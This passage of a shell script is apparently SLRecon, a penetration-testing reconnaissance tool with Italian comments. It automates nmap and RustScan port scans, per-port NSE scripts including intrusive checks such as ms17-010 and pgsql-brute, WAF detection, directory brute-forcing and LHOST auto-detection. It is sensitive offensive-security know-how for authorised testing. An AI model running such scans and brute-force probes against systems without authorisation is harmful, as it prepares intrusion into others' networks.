      printf "%s\n" 143 > "$_pwj_status_file"
      exit 143
    }
    trap '_pwj_stop_child' HUP INT TERM
    if _has setsid; then
      setsid stdbuf -oL -eL "$@" < /dev/null > "$_pwj_fifo" 2>&1 &
      _pwj_has_group=1
    else
      stdbuf -oL -eL "$@" < /dev/null > "$_pwj_fifo" 2>&1 &
    fi
    _pwj_child=$!
    wait "$_pwj_child"
    _pwj_status=$?
    printf "%s\n" "$_pwj_status" > "$_pwj_status_file"
  ) &
  _pwj_worker=$!

  (
    # Un solo processo helper per job: riceve i finding dal descrittore 3.
    if [ -n "$SCAN_DIR" ] && mkfifo "$_PW_TMP/${_pwj_key}.events" 2>/dev/null; then
      python3 "$_SL_HELPER" lines "$SCAN_DIR" wordlists "$_pwj_port" "$_pwj_label" \
        < "$_PW_TMP/${_pwj_key}.events" 2>>"$_SL_TMP/helper.log" &
      exec 3> "$_PW_TMP/${_pwj_key}.events"
    else
      exec 3> /dev/null
    fi
    stdbuf -oL tr '\r' '\n' < "$_pwj_fifo" | while IFS= read -r _pwj_line || [ -n "$_pwj_line" ]; do
      [ -n "$_pwj_line" ] || continue
      emit "[$_pwj_label] $_pwj_line"
      [ -n "$_pwj_capture" ] && printf "%s\n" "$_pwj_line" >> "$_pwj_capture"

      _pwj_clean=$(printf "%s\n" "$_pwj_line" | _strip_colors)
      printf "[%s] %s\n" "$_pwj_label" "$_pwj_clean" >> "$OUTDIR/wordlists.txt"
      case "$_pwj_label" in
        ferox:*|gobuster:*)
          if echo "$_pwj_clean" | grep -qE 'https?://|\(Status:[[:space:]]*[0-9]+'; then
            printf "%s\n" "$_pwj_clean" >&3
            _rec_only "[ENUM] Directory finding on :$_pwj_port → $_pwj_clean"
          fi
          ;;
        vhost:*)
          case "$_pwj_clean" in
            Terminated|Killed) : ;;
            *)
              if echo "$_pwj_clean" | grep -qE 'Status:[[:space:]]*[0-9]+|^[A-Za-z0-9][A-Za-z0-9._-]*$'; then
                printf "%s\n" "$_pwj_clean" >&3
                _rec_only "[ENUM] VHost finding on :$_pwj_port → $_pwj_clean"
              fi
              ;;
          esac
          ;;
        *)
          # wpscan / nikto / arjun: righe di risultato, non di avanzamento
          case "$_pwj_clean" in "+ "*|"[+]"*|"[!]"*|" | [!]"*) printf "%s\n" "$_pwj_clean" >&3 ;; esac
          ;;
      esac
    done
    exec 3>&-
    wait
  ) &
  _pwj_reader=$!

  _PW_KEYS="$_PW_KEYS $_pwj_key"
  _PW_WORKERS="$_PW_WORKERS $_pwj_worker"
  _PW_READERS="$_PW_READERS $_pwj_reader"
  _PW_COUNT=$((_PW_COUNT + 1))
  return 0
}

# ── Setup output directory ───────────────────────────────────
# OUTDIR è sempre una cartella valida: recon/<id>/raw, oppure (script da solo)
# ./slrecon_<target> con -o e una cartella temporanea senza.
if [ -z "$SCAN_DIR" ] && [ -n "$_SL_HELPER" ]; then
  if [ "$PHASE" = "report" ]; then
    SCAN_DIR=$(python3 "$_SL_HELPER" latest "$TARGET") || {
      echo "Nessuna scansione salvata per $TARGET"; exit 1; }
  else
    _mode=FULL
    [ "$MEDIUM" -eq 1 ] && _mode=MEDIUM
    [ "$FAST" -eq 1 ] && _mode=FAST
    [ -n "$PHASE" ] && _mode=$(printf '%s' "$PHASE" | tr '[:lower:]' '[:upper:]')
    SCAN_DIR=$(python3 "$_SL_HELPER" alloc "$TARGET" "$_mode" "$SCAN_NAME") || SCAN_DIR=""
  fi
elif [ -z "$_SL_HELPER" ]; then
  SCAN_DIR=""
fi

if [ -n "$SCAN_DIR" ]; then
  OUTDIR="$SCAN_DIR/raw"
  SAVE=1
elif [ "$SAVE" -eq 1 ]; then
  OUTDIR="slrecon_$(printf '%s' "${SCAN_NAME:-$TARGET}" | tr -c 'A-Za-z0-9._-' '_')"
else
  OUTDIR="$_SL_TMP/out"
fi
mkdir -p "$OUTDIR" || exit 1
MIRROR_DIR="${SCAN_DIR:-$OUTDIR}/mirror"

if [ "$SAVE" -eq 1 ] && [ "$WORDLIST_WORKER" -eq 0 ]; then
  REPORT_FILE="$OUTDIR/report.txt"
  [ "$PHASE" = "report" ] || : > "$REPORT_FILE"
fi

# Una fase singola riparte dalle porte trovate dall'ultima scansione del target.
case "$PHASE" in
  web|services|wordlists)
    if [ -n "$SCAN_DIR" ] && [ "$WORDLIST_WORKER" -eq 0 ]; then
      _prev=$(python3 "$_SL_HELPER" latest-ports "$TARGET" 2>/dev/null) || _prev=""
      for _pf in open_ports.txt open_udp_ports.txt service_version.txt udp.txt; do
        [ -n "$_prev" ] && [ -f "$_prev/raw/$_pf" ] && cp "$_prev/raw/$_pf" "$OUTDIR/$_pf"
      done
    fi
    ;;
esac
[ "$PHASE" = "report" ] && SCAN_CLOSED=1   # rilegge una scansione già conclusa

# ── Auto-detect LHOST ────────────────────────────────────────
if [ -z "$LHOST" ]; then
  for f in /proc/net/tcp /proc/net/tcp6; do
    [ -r "$f" ] || continue
    _candidate=$(awk '$4 == "01" {split($3,a,":"); if (a[1] != "00000000" && a[1] != "0100007F") print a[1]}' "$f" 2>/dev/null | head -1)
    if [ -n "$_candidate" ]; then
      _hex="$_candidate"
      _a=$(printf "%d" "0x$(echo "$_hex" | cut -c7-8)" 2>/dev/null)
      _b=$(printf "%d" "0x$(echo "$_hex" | cut -c5-6)" 2>/dev/null)
      _c=$(printf "%d" "0x$(echo "$_hex" | cut -c3-4)" 2>/dev/null)
      _d=$(printf "%d" "0x$(echo "$_hex" | cut -c1-2)" 2>/dev/null)
      LHOST="$_a.$_b.$_c.$_d"
      break
    fi
  done
fi

# ── Recommendations collector ────────────────────────────────
_RECS_FILE="$_SL_TMP/recs"
: > "$_RECS_FILE"
_rec_only() { echo "$1" >> "$_RECS_FILE"; }

# Registra la raccomandazione e il relativo evento: [WARN] → warning,
# [ENUM]/[PRIVESC] → finding della fase corrente.
_rec() {
  _rec_only "$1"
  [ -n "$SCAN_DIR" ] || return 0
  case "$1" in
    "[WARN] "*)
      _rec_cmd=""; _rec_err=""
      case "$1" in
        *wordlist*missing*) _rec_err="wordlist not found" ;;
        *missing*)
          _rec_err="command not found"
          _rec_cmd=$(printf '%s' "$1" | sed -n 's/.*(\([^ )]*\) missing.*/\1/p')
          ;;
        *unavailable*|*"stopped by user"*) ;;
        *)
          _rec_cmd=$(cat "$_SL_TMP/failed_cmd" 2>/dev/null)
          [ -n "$_rec_cmd" ] && _rec_err=$(cat "$_SL_TMP/failed_err" 2>/dev/null)
          ;;
      esac
      : > "$_SL_TMP/failed_cmd"
      _ev warning "" "$EV_PORT" error "${1#"[WARN] "}" \
        "command=$_rec_cmd" "stderr=$_rec_err" "step=$EV_TYPE"
      ;;
    "[ENUM] "*)    _ev "$EV_TYPE" tcp "$EV_PORT" finding "${1#"[ENUM] "}" ;;
    "[PRIVESC] "*) _ev "$EV_TYPE" tcp "$EV_PORT" finding "${1#"[PRIVESC] "}" "severity=high" ;;
  esac
}

# ── Auto-calibrate default response size ─────────────────────
_calibrate() {
  _cal_base="$1"
  _s1=$(curl -sk -o /dev/null -w '%{size_download}' -m 2 "$_cal_base/slr_cal_aa$$" 2>/dev/null) || _s1=""
  _s2=$(curl -sk -o /dev/null -w '%{size_download}' -m 2 "$_cal_base/slr_cal_bb$$" 2>/dev/null) || _s2=""
  if [ -n "$_s1" ] && [ -n "$_s2" ] && [ "$_s1" = "$_s2" ] && [ "$_s1" -gt 0 ] 2>/dev/null; then
    echo "$_s1"
  else
    echo ""
  fi
}

# ── Nmap flags ───────────────────────────────────────────────
# NMAP_USER: opzioni volute dall'utente, valide per ogni scan.
# NMAP_BASE: le stesse più -Pn se l'host discovery non riceve risposta; non si
# applica a tcp_normal e tcp_no_arp, che servono da confronto per tcp_pn.
NMAP_USER=""
case "$TARGET" in *:*) NMAP_USER="-6" ;; esac
[ "$NO_PING" -eq 1 ] && NMAP_USER="$NMAP_USER -Pn"
NMAP_BASE="$NMAP_USER"

# Unisce liste di porte separate da virgola, ordinate e senza doppioni.
_merge_ports() {
  printf '%s\n' "$@" | tr ',' '\n' | grep -E '^[0-9]+$' | sort -nu | tr '\n' ',' | sed 's/,$//'
}

# Porte "open" (non open|filtered) nell'output testuale di nmap.
_open_in() {
  _merge_ports "$(grep -oE '^[0-9]+/(tcp|udp)[[:space:]]+open([[:space:]]|$)' "$1" 2>/dev/null | cut -d/ -f1)"
}

# _nmap_profile <step> <porte di confronto | -> <opzioni nmap...>
# Salva raw/<step>.xml, registra gli eventi e lascia le porte in NMAP_OPEN.
_nmap_profile() {
  _np_step="$1"; _np_base="$2"; shift 2
  _np_xml="$OUTDIR/$_np_step.xml"
  _np_txt="$OUTDIR/$_np_step.txt"
  # Creati qui, così restano dell'utente anche quando nmap gira con sudo.
  : > "$_np_xml"; : > "$_np_txt"
  EV_TYPE="$_np_step"; EV_PORT=""
  case "$_np_step" in host_discovery) _np_limit=60s ;; tcp_full) _np_limit=900s ;; *) _np_limit=300s ;; esac
  _step "$_np_step" running "raw/$_np_step.xml"
  _run_logged "Nmap $_np_step" "$_np_txt" \
    $PRIV_CMD timeout -k 5s "$_np_limit" nmap "$@" --stats-every 10s -oX "$_np_xml" "$TARGET"
  _np_rc=$?
  if [ "$_np_base" = "-" ]; then
    _helper nmap "$SCAN_DIR" "$_np_step" "$_np_xml" "$_np_rc"
  else
    _helper nmap "$SCAN_DIR" "$_np_step" "$_np_xml" "$_np_rc" "$_np_base"
  fi
  NMAP_OPEN=$(_open_in "$_np_txt")
  return "$_np_rc"
}

# Porte HTTP riconosciute da -sV (esclude RPC over HTTP di Windows).
_http_ports_from() {
  grep -iE 'http' "$1" 2>/dev/null | grep -viE 'ncacn_http' | grep -oE '^[0-9]+/tcp' | \
    cut -d/ -f1 | sort -nu | tr '\n' ' '
}

_web_proto() {
  if grep -qE "^$1/tcp.*ssl/" "$OUTDIR/service_version.txt" 2>/dev/null; then
    echo https; return
  fi
  case "$1" in 443|8443|*43) echo https ;; *) echo http ;; esac
}

# ══════════════════════════════════════════════════════════════
#                         BANNER
# ══════════════════════════════════════════════════════════════
emit_raw ""
emit_raw "${B}╔══════════════════════════════════════════════╗${N}"
emit_raw "${B}║${W}    SLRecon — Automated Reconnaissance        ${B}║${N}"
emit_raw "${B}║${G}              SeaLion Toolkit                 ${B}║${N}"
emit_raw "${B}╚══════════════════════════════════════════════╝${N}"
emit_raw ""
info "Target: $TARGET"
info "Mode: $([ "$GENTLE" -eq 1 ] && echo 'GENTLE' || { [ "$FAST" -eq 1 ] && echo 'FAST'; } || { [ "$MEDIUM" -eq 1 ] && echo 'MEDIUM' || echo 'FULL'; })"
[ -n "$PHASE" ] && info "Phase: $PHASE"
[ "$SAVE" -eq 1 ] && info "Output: $OUTDIR/"
emit_raw ""

# ══════════════════════════════════════════════════════════════
#              PHASE 1 — PORT SCAN
# ══════════════════════════════════════════════════════════════
phase_ports() {
  phase_hdr "PORT SCAN"

  if ! _has rustscan && ! _has nmap; then
    hi "rustscan/nmap not found — skipping port scan"
    _rec "[WARN] Port scan skipped (rustscan/nmap missing)"
    return
  fi

  PORTS_NORMAL=""; _ports_pn=""; _ports_no_arp=""; _ports_full=""
  if _has nmap; then
    _discover_host
    if [ "$COMPARE" -eq 1 ]; then _scan_tcp_compare
    elif [ "$FAST" -eq 1 ]; then _scan_tcp_top
    fi
  else
    EV_TYPE="tcp_normal"
    warn "nmap not installed — only RustScan discovery is available"
    _rec "[WARN] Nmap profiles skipped (nmap missing)"
  fi
  [ "$FAST" -eq 1 ] || _scan_tcp_full

  OPEN_TCP_PORTS=$(_merge_ports "$PORTS_NORMAL" "$_ports_pn" "$_ports_no_arp" "$_ports_full")
  printf "%s\n" "$OPEN_TCP_PORTS" > "$OUTDIR/open_ports.txt"
  if [ -n "$OPEN_TCP_PORTS" ]; then
    info "Open TCP ports: $OPEN_TCP_PORTS"
  else
    warn "No open TCP ports found"
  fi

  if _has nmap; then
    [ -n "$OPEN_TCP_PORTS" ] && _scan_services
    [ "$FAST" -eq 1 ] || _scan_conditional
    [ "$FAST" -eq 1 ] || _scan_udp
    if [ -n "$OPEN_TCP_PORTS$OPEN_UDP_PORTS" ]; then
      _scan_nse
    fi
  fi

  info "Port scan completed ($(_elapsed))"
}

# Un solo -sn. Da qui in poi l'host è noto: -Pn evita che ogni nmap lo ripinghi.
_discover_host() {
  if [ "$NO_PING" -eq 0 ]; then
    section "HOST DISCOVERY"
    _nmap_profile host_discovery - $NMAP_USER -sn
    grep -q 'Host is up' "$OUTDIR/host_discovery.txt" || \
      warn "Host does not answer discovery — scanning anyway (-Pn)"
    NMAP_BASE="$NMAP_USER -Pn"
  fi
  _tcp_mode="-sT"
  [ "$SUDO_READY" -eq 1 ] && _tcp_mode="-sS"
}

# --fast: solo le 1000 porte più comuni, al posto di tcp_full.
_scan_tcp_top() {
  section "TCP SCAN — default 1000 ports"
  _rate=""
  [ "$GENTLE" -eq 1 ] && _rate="--max-rate 20 --max-retries 1"
  _nmap_profile tcp_normal - $NMAP_BASE "$_tcp_mode" $_rate
  PORTS_NORMAL="$NMAP_OPEN"
}

# --compare: ripete le stesse 1000 porte con e senza ping/ARP per vedere come
# reagisce un firewall. Triplica il traffico, quindi solo su richiesta.
_scan_tcp_compare() {
  section "TCP SCAN — comparison profiles"
  _nmap_profile tcp_normal - $NMAP_USER "$_tcp_mode"
  PORTS_NORMAL="$NMAP_OPEN"
  if [ "$NO_PING" -eq 0 ]; then
    _nmap_profile tcp_pn "$PORTS_NORMAL" $NMAP_USER -Pn
    _ports_pn="$NMAP_OPEN"
  fi
  _nmap_profile tcp_no_arp "$PORTS_NORMAL" $NMAP_USER --disable-arp-ping
  _ports_no_arp="$NMAP_OPEN"
}

_scan_tcp_full() {
  _range_label="all 65535 ports"; _rs_range=""; _nm_range="-p-"
  if [ "$MEDIUM" -eq 1 ]; then
    _range_label="ports 1-10000"; _rs_range="-r 1-10000"; _nm_range="-p 1-10000"
  fi
  section "TCP DISCOVERY — $_range_label"
  EV_TYPE="tcp_full"; EV_PORT=""

  if _has rustscan; then
    _step tcp_full running "raw/tcp_full.txt"
    : > "$OUTDIR/tcp_full.txt"
    _run_logged "RustScan TCP discovery" "$OUTDIR/tcp_full.txt" \
      rustscan -a "$TARGET" $_rs_range --ulimit 5000 -b 500 -t 1500 --greppable
    _rs_status=$?
    # greppable: "ip -> [22,80]"
    _ports_full=$(_merge_ports "$(grep -oE '\[[0-9,]+\]' "$OUTDIR/tcp_full.txt" | tr -d '[]')")
    if [ "$_rs_status" -eq 0 ] && [ -n "$_ports_full" ]; then
      _helper ports "$SCAN_DIR" tcp_full "$_ports_full" "raw/tcp_full.txt"
      return
    fi
    _has nmap && info "RustScan returned no usable result — falling back to nmap"
  fi
  if _has nmap; then
    _nmap_profile tcp_full - $NMAP_BASE "$_tcp_mode" $_nm_range --min-rate 300 --max-rate 1000 --max-retries 2
    _ports_full=$(_merge_ports "$_ports_full" "$NMAP_OPEN")
  elif [ "$_rs_status" -eq 0 ]; then
    _step tcp_full done
  else
    _step tcp_full error
  fi
}

# Versioni e sistema operativo in una sola esecuzione, sulle porte già aperte
_scan_services() {
  section "SERVICE DETECTION"
  info "Version detection on: $OPEN_TCP_PORTS"
  SERVICES_FILE="$OUTDIR/service_version.txt"
  _sv_os=""; _sv_level=5
  [ "$GENTLE" -eq 1 ] && _sv_level=2
  [ "$FAST" -eq 0 ] && [ "$SUDO_READY" -eq 1 ] && _sv_os="-O --osscan-guess"
  _nmap_profile service_version - $NMAP_BASE -sV --version-intensity "$_sv_level" $_sv_os -p "$OPEN_TCP_PORTS"
  # Il sistema operativo arriva dalla stessa esecuzione di -sV.
  [ -n "$_sv_os" ] && _helper nmap "$SCAN_DIR" os_detect "$OUTDIR/service_version.xml" "$_np_rc"
  # Il riepilogo e la scelta delle porte web leggono la tabella ricavata
  # dall'XML; senza helper resta l'output testuale di nmap.
  if [ -n "$SCAN_DIR" ] && _helper services "$OUTDIR/service_version.xml" > "$_SL_TMP/services" \
      && [ -s "$_SL_TMP/services" ]; then
    cp "$_SL_TMP/services" "$SERVICES_FILE"
  fi
}

# Profili che partono solo se le condizioni lo richiedono: tcp_ack, ipv6
_scan_conditional() {
  _ack_ports=""
  for _ack_src in tcp_normal tcp_pn; do
    [ "$COMPARE" -eq 1 ] && [ -z "$_ack_ports" ] && [ -s "$OUTDIR/$_ack_src.xml" ] && \
      _ack_ports=$(_helper ackports "$OUTDIR/$_ack_src.xml")
  done
  if [ -n "$_ack_ports" ]; then
    if [ "$SUDO_READY" -eq 1 ]; then
      section "TCP ACK SCAN"
      info "More than 80% of the ports are filtered — checking firewall rules"
      _nmap_profile tcp_ack - $NMAP_BASE -sA -p "$_ack_ports"
    else
      warn "ACK scan skipped — sudo/root privileges unavailable"
      EV_TYPE="tcp_ack"; EV_PORT=""
      _rec "[WARN] TCP ACK scan skipped (sudo/root unavailable)"
    fi
  fi

  case "$TARGET" in *:*) return ;; esac
  if getent ahostsv6 "$TARGET" 2>/dev/null | awk '{print $1}' | grep ':' | grep -qv '^::ffff:'; then
    section "IPV6 SCAN"
    _v6_mode="-sT"
    [ "$SUDO_READY" -eq 1 ] && _v6_mode="-sS"
    _nmap_profile ipv6 - -6 $NMAP_USER -Pn "$_v6_mode"
  fi
}

_scan_udp() {
  EV_TYPE="udp"; EV_PORT=""
  if [ "$SUDO_READY" -ne 1 ]; then
    warn "UDP scan skipped — sudo/root privileges unavailable"
    _rec "[WARN] UDP scan skipped (sudo/root unavailable)"
    return
  fi
  _udp_count=50
  [ "$MEDIUM" -eq 1 ] && _udp_count=20
  section "UDP SCAN — top $_udp_count"
  UDP_SERVICES_FILE="$OUTDIR/udp.txt"
  _nmap_profile udp - $NMAP_BASE -sU --top-ports "$_udp_count"
  OPEN_UDP_PORTS="$NMAP_OPEN"
  if [ -n "$OPEN_UDP_PORTS" ]; then
    info "Open UDP ports: $OPEN_UDP_PORTS"
  else
    info "No open UDP ports found in the selected top-port set"
  fi
  printf "%s\n" "$OPEN_UDP_PORTS" > "$OUTDIR/open_udp_ports.txt"
}

# _nse_run <nome file> <porte> <tcp|udp> <script>
_nse_run() {
  _nr_xml="$OUTDIR/$1.xml"
  : > "$_nr_xml"
  EV_PORT=""
  case "$2" in *,*) ;; *) EV_PORT="$2" ;; esac
  info "NSE on $2/$3: $4"
  if [ "$3" = "udp" ]; then
    _run_logged "Nmap NSE on $2/udp" "$OUTDIR/$1.txt" $PRIV_CMD timeout -k 5s 120s nmap $NMAP_BASE -sU \
      --script "$4" --script-timeout 30s -p "$2" --stats-every 10s -oX "$_nr_xml" "$TARGET"
  else
    _run_logged "Nmap NSE on $2/tcp" "$OUTDIR/$1.txt" timeout -k 5s 180s nmap $NMAP_BASE \
      --script "$4" --script-timeout 30s -p "$2" --stats-every 10s -oX "$_nr_xml" "$TARGET"
  fi
  if [ -n "$EV_PORT" ]; then
    _helper nse "$SCAN_DIR" "$_nr_xml" "$EV_PORT"
  else
    _helper nse "$SCAN_DIR" "$_nr_xml"
  fi
}

# Script NSE per i soli protocolli trovati. Due esecuzioni distinte:
# nse_<porta>.xml per gli script default/safe, nse_<porta>_verify.xml per
# quelli di verifica (intrusivi). Le altre porte condividono nse_other.xml.
_scan_nse() {
  section "NSE SCRIPTS"
  if [ "$GENTLE" -eq 1 ]; then _scan_nse_gentle; return; fi
  EV_TYPE="nse"
  _step nse running
  _nse_http=",$( [ -n "$SERVICES_FILE" ] && _http_ports_from "$SERVICES_FILE" | tr ' ' ','),"
  _nse_other=""
  for _p in $(echo "$OPEN_TCP_PORTS" | tr ',' ' '); do
    _safe=""; _verify=""
    case "$_p" in
      21)          _safe="ftp-anon,ftp-syst" ;;
      25|465|587)  _safe="smtp-commands"; _verify="smtp-enum-users,smtp-open-relay" ;;
      53)          _safe="dns-nsid"; _verify="dns-zone-transfer" ;;
      110|995)     _safe="pop3-capabilities" ;;
      111)         _safe="rpcinfo,nfs-ls,nfs-showmount,nfs-statfs" ;;
      139|445)
        # Stesso servizio: con entrambe aperte basta la 445.
        case "$_p,$OPEN_TCP_PORTS," in 139,*,445,*) continue ;; esac
        _safe="smb-os-discovery"; _verify="smb-vuln-ms17-010"
        # Share e utenti li legge già enum4linux: non li si chiede due volte.
        _has enum4linux-ng || _has enum4linux || _verify="$_verify,smb-enum-shares,smb-enum-users" ;;
      143|993)     _safe="imap-capabilities" ;;
      389|636)     _safe="ldap-rootdse,ldap-search" ;;
      2049)        _safe="nfs-ls,nfs-showmount,nfs-statfs" ;;
      3306)        _safe="mysql-info"; _verify="mysql-enum,mysql-empty-password" ;;
      3389)        _safe="rdp-enum-encryption,rdp-ntlm-info" ;;
      5432)        _verify="pgsql-brute" ;;
      5900|5901)   _safe="vnc-info" ;;
      6379)        _safe="redis-info" ;;
      8009)        _safe="ajp-methods" ;;
      27017)       _safe="mongodb-info,mongodb-databases" ;;
      80|443|8080|8443|8000|3000) _safe="http" ;;
      *) case "$_nse_http" in *",$_p,"*) _safe="http" ;; esac ;;
    esac
    if [ "$_safe" = "http" ]; then
      _safe="http-title,http-headers,http-methods,http-robots.txt"
      # http-enum prova circa 2000 percorsi: inutile se parte già un dir scan.
      if [ "$FAST" -eq 1 ] || [ -n "$PHASE" ] || ! { _has feroxbuster || _has gobuster; }; then
        _verify="http-enum"
      fi
      [ "$(_web_proto "$_p")" = "https" ] && _safe="$_safe,ssl-cert,ssl-enum-ciphers"
    fi
    case "$_p" in 465|587|993|995) _safe="$_safe,ssl-cert" ;; esac

    if [ -z "$_safe$_verify" ]; then
      _nse_other="$_nse_other,$_p"
      continue
    fi
    [ -n "$_safe" ] && _nse_run "nse_$_p" "$_p" tcp "(default and safe),$_safe"
    [ -n "$_verify" ] && _nse_run "nse_${_p}_verify" "$_p" tcp "$_verify"
  done
  [ -n "$_nse_other" ] && _nse_run nse_other "${_nse_other#,}" tcp "default and safe"

  for _p in $(echo "$OPEN_UDP_PORTS" | tr ',' ' '); do
    case "$_p" in
      53)  _nse_run nse_udp_53 53 udp "dns-nsid,dns-recursion" ;;
      123) _nse_run nse_udp_123 123 udp "ntp-info" ;;
      137) _nse_run nse_udp_137 137 udp "nbstat" ;;
      161) _nse_run nse_udp_161 161 udp "snmp-info,snmp-sysdescr" ;;
    esac
  done
  _step nse done
  EV_PORT=""
}

# --gentle: solo script che leggono ciò che il servizio dichiara da sé, senza
# login (ftp-anon e ftp-syst entrano come anonymous) né categorie intere.
_scan_nse_gentle() {
  EV_TYPE="nse"
  _step nse running
  _nse_http=",$( [ -n "$SERVICES_FILE" ] && _http_ports_from "$SERVICES_FILE" | tr ' ' ','),"
  for _p in $(echo "$OPEN_TCP_PORTS" | tr ',' ' '); do
    case "$_p" in
      25|587)  _safe="smtp-commands" ;;
      465)     _safe="smtp-commands,ssl-cert" ;;
      110)     _safe="pop3-capabilities" ;;
      995)     _safe="pop3-capabilities,ssl-cert" ;;
      143)     _safe="imap-capabilities" ;;
      993)     _safe="imap-capabilities,ssl-cert" ;;
      111)     _safe="rpcinfo" ;;
      445)     _safe="smb2-security-mode" ;;
      389|636) _safe="ldap-rootdse" ;;
      3306)    _safe="mysql-info" ;;
      3389)    _safe="rdp-ntlm-info" ;;
      *)
        case "$_nse_http" in *",$_p,"*) ;; *) continue ;; esac
        _safe="http-title"
        [ "$(_web_proto "$_p")" = "https" ] && _safe="$_safe,ssl-cert" ;;
    esac
    _nse_run "nse_$_p" "$_p" tcp "$_safe"
  done
  _step nse done
  EV_PORT=""
}

# ══════════════════════════════════════════════════════════════
#              PHASE 2 — WEB ENUMERATION
# ══════════════════════════════════════════════════════════════
phase_web() {
  phase_hdr "WEB ENUMERATION"

  # Determine HTTP ports from scan results or common ones
  EV_TYPE="web"; EV_PORT=""
  _http_ports=$(_http_ports_from "$OUTDIR/service_version.txt")
  if [ -z "$_http_ports" ]; then
    for _tp in 80 443 8080 8443 8000 3000 8888; do
      if nc -z -w 2 "$TARGET" "$_tp" 2>/dev/null; then
        _http_ports="$_http_ports $_tp"
      fi
    done
  fi

  if [ -z "$_http_ports" ]; then
    warn "No HTTP ports detected — skipping web enum"
    return
  fi

  info "HTTP ports found: $_http_ports"

  _step web running "raw/web_${_http_ports%% *}.txt"

  for _hp in $_http_ports; do
    _proto=$(_web_proto "$_hp")
    _base="${_proto}://${TARGET}:${_hp}"
    SECTION_FILE="$OUTDIR/web_${_hp}.txt"
    : > "$SECTION_FILE"
    EV_PORT="$_hp"

    section "WEB — $_base"

    # ── WAF detection ──
    if [ "$GENTLE" -eq 1 ]; then
      info "WAF detection skipped (--gentle: wafw00f sends attack payloads)"
    elif _has wafw00f; then
      info "WAF detection..."
      _waf=$(timeout -k 5s 20s wafw00f "$_base" 2>&1)
      _waf_status=$?
      if [ "$_waf_status" -eq 124 ] || [ "$_waf_status" -eq 137 ]; then
        warn "wafw00f timed out on $_base"
        _rec "[WARN] wafw00f timed out on $_base"
      elif [ "$_waf_status" -ne 0 ]; then
        warn "wafw00f failed on $_base (exit $_waf_status)"
        [ -n "$_waf" ] && emit "$_waf"
        _rec "[WARN] wafw00f failed on $_base (exit $_waf_status)"
      elif echo "$_waf" | grep -qi "is behind"; then
        _waf_name=$(echo "$_waf" | grep -i "is behind" | head -1)
        hi "WAF detected: $_waf_name"
        _rec "[INFO] WAF detected on $_base: $_waf_name — may need to adjust payloads"
      else
        info "No WAF detected"
      fi
    else
      warn "wafw00f not installed — WAF detection skipped"
      _rec "[WARN] WAF detection skipped on :$_hp (wafw00f missing)"
    fi

    # ── Headers + tech ──
    emit_raw "\n${W}--- Headers ---${N}"
    _headers=$(curl -skI -m 5 "$_base/" 2>/dev/null | tr -d '\r') || true
    _server=""; _powered=""; _location=""
    if [ -n "$_headers" ]; then
      emit "$_headers"
      [ -n "$OUTDIR" ] && echo "$_headers" > "$OUTDIR/headers_${_hp}.txt"

      _server=$(echo "$_headers" | grep -i '^Server:' | head -1 | cut -d: -f2- | xargs)
      _powered=$(echo "$_headers" | grep -i '^X-Powered-By:' | head -1 | cut -d: -f2- | xargs)
      _location=$(echo "$_headers" | grep -i '^Location:' | head -1 | cut -d: -f2- | xargs)
      _ev web tcp "$_hp" headers "$(echo "$_headers" | head -1)${_server:+ — $_server}" \
        "product=$_server" "powered_by=$_powered" "location=$_location" "output=$_headers"
      [ -n "$_server" ] && info "Server: $_server"
      [ -n "$_powered" ] && info "Powered by: $_powered"
      [ -n "$_server" ] && _rec "[ENUM] Web server on :$_hp → $_server — search for CVEs"
      [ -n "$_powered" ] && _rec "[ENUM] $_powered on :$_hp — search for CVEs"
    fi

    # ── Redirect e root vuota ──
    _get=$(curl -sk -o /dev/null -w '%{http_code} %{size_download} %{redirect_url}' -m 5 "$_base/" 2>/dev/null) || true
    _get_code=${_get%% *}; _get_rest=${_get#* }; _get_size=${_get_rest%% *}
    [ -z "$_location" ] && _location=${_get_rest#* }
    if [ -n "$_location" ]; then
      info "Redirect: $_location"
      _ev web tcp "$_hp" redirect "Redirect verso $_location" "location=$_location"
      _redir_host=$(echo "$_location" | sed -n 's#^[a-zA-Z]*://\([^/:]*\).*#\1#p')
      if [ -n "$_redir_host" ] && [ "$_redir_host" != "$TARGET" ]; then
        _rec "[ENUM] :$_hp redirects to $_redir_host — add it to /etc/hosts and scan it"
      fi
    fi
    _empty=0
    echo "$_headers" | grep -qiE '^Content-Length:[[:space:]]*0[[:space:]]*$' && _empty=1
    [ "${_get_size:-}" = "0" ] && [ "$_get_code" != "000" ] && _empty=1
    if [ "$_empty" -eq 1 ]; then
      hi "Empty root page on :$_hp (Content-Length: 0) — checking redirect, headers and common files"
      _ev web tcp "$_hp" empty-root "GET / vuota su :$_hp (HTTP $_get_code, Content-Length: 0)" \
        "location=$_location" "product=$_server" "powered_by=$_powered" "status=$_get_code"
      [ "$GENTLE" -eq 1 ] || _probe_common_files
    fi

    # ── SSL/TLS check ──
    if [ "$GENTLE" -eq 1 ] || [ -s "$OUTDIR/nse_${_hp}.txt" ]; then
      :  # certificato e cipher già letti dagli script NSE
    elif [ "$_proto" = "https" ] || [ "$_hp" = "443" ]; then
      if _has nmap; then
        info "SSL/TLS cipher check..."
        nmap $NMAP_BASE --script ssl-enum-ciphers --script-timeout 30s -p "$_hp" "$TARGET" 2>/dev/null | grep --line-buffered -E 'TLSv|SSLv|VULNERABLE|WARNING' | while IFS= read -r line; do
          emit "  $line"
        done
      else
        warn "nmap non installato — check cipher SSL/TLS saltato"
        _rec "[WARN] SSL/TLS cipher check skipped on :$_hp (nmap missing)"
      fi
    fi

    # ── robots.txt + sitemap ──
    emit_raw "\n${W}--- robots.txt ---${N}"
    _robots=$(curl -sk -m 5 "$_base/robots.txt" 2>/dev/null) || true
    if echo "$_robots" | grep -qiE 'disallow|allow|sitemap'; then
      emit "$_robots"
      [ -n "$OUTDIR" ] && echo "$_robots" > "$OUTDIR/robots_${_hp}.txt"
      _ev web tcp "$_hp" robots "robots.txt su :$_hp" "output=$(printf '%s' "$_robots" | head -c 9000)"
      _rec "[ENUM] robots.txt found on :$_hp — review disallowed paths"
    else
      info "No robots.txt"
    fi

    _sitemap=$(curl -sk -m 5 "$_base/sitemap.xml" 2>/dev/null) || true
    if echo "$_sitemap" | grep -qi '<urlset\|<sitemapindex'; then
      info "sitemap.xml found"
      echo "$_sitemap" | grep -oE 'https?://[^<"]+' | head -20 | while read -r _su; do
        emit "  $_su"
      done
      [ -n "$OUTDIR" ] && echo "$_sitemap" > "$OUTDIR/sitemap_${_hp}.xml"
    fi

    # ── CMS detection ──
    emit_raw "\n${W}--- CMS detection ---${N}"
    _body=$(curl -sk -m 5 "$_base/" 2>/dev/null | head -100) || true
    _cms=""
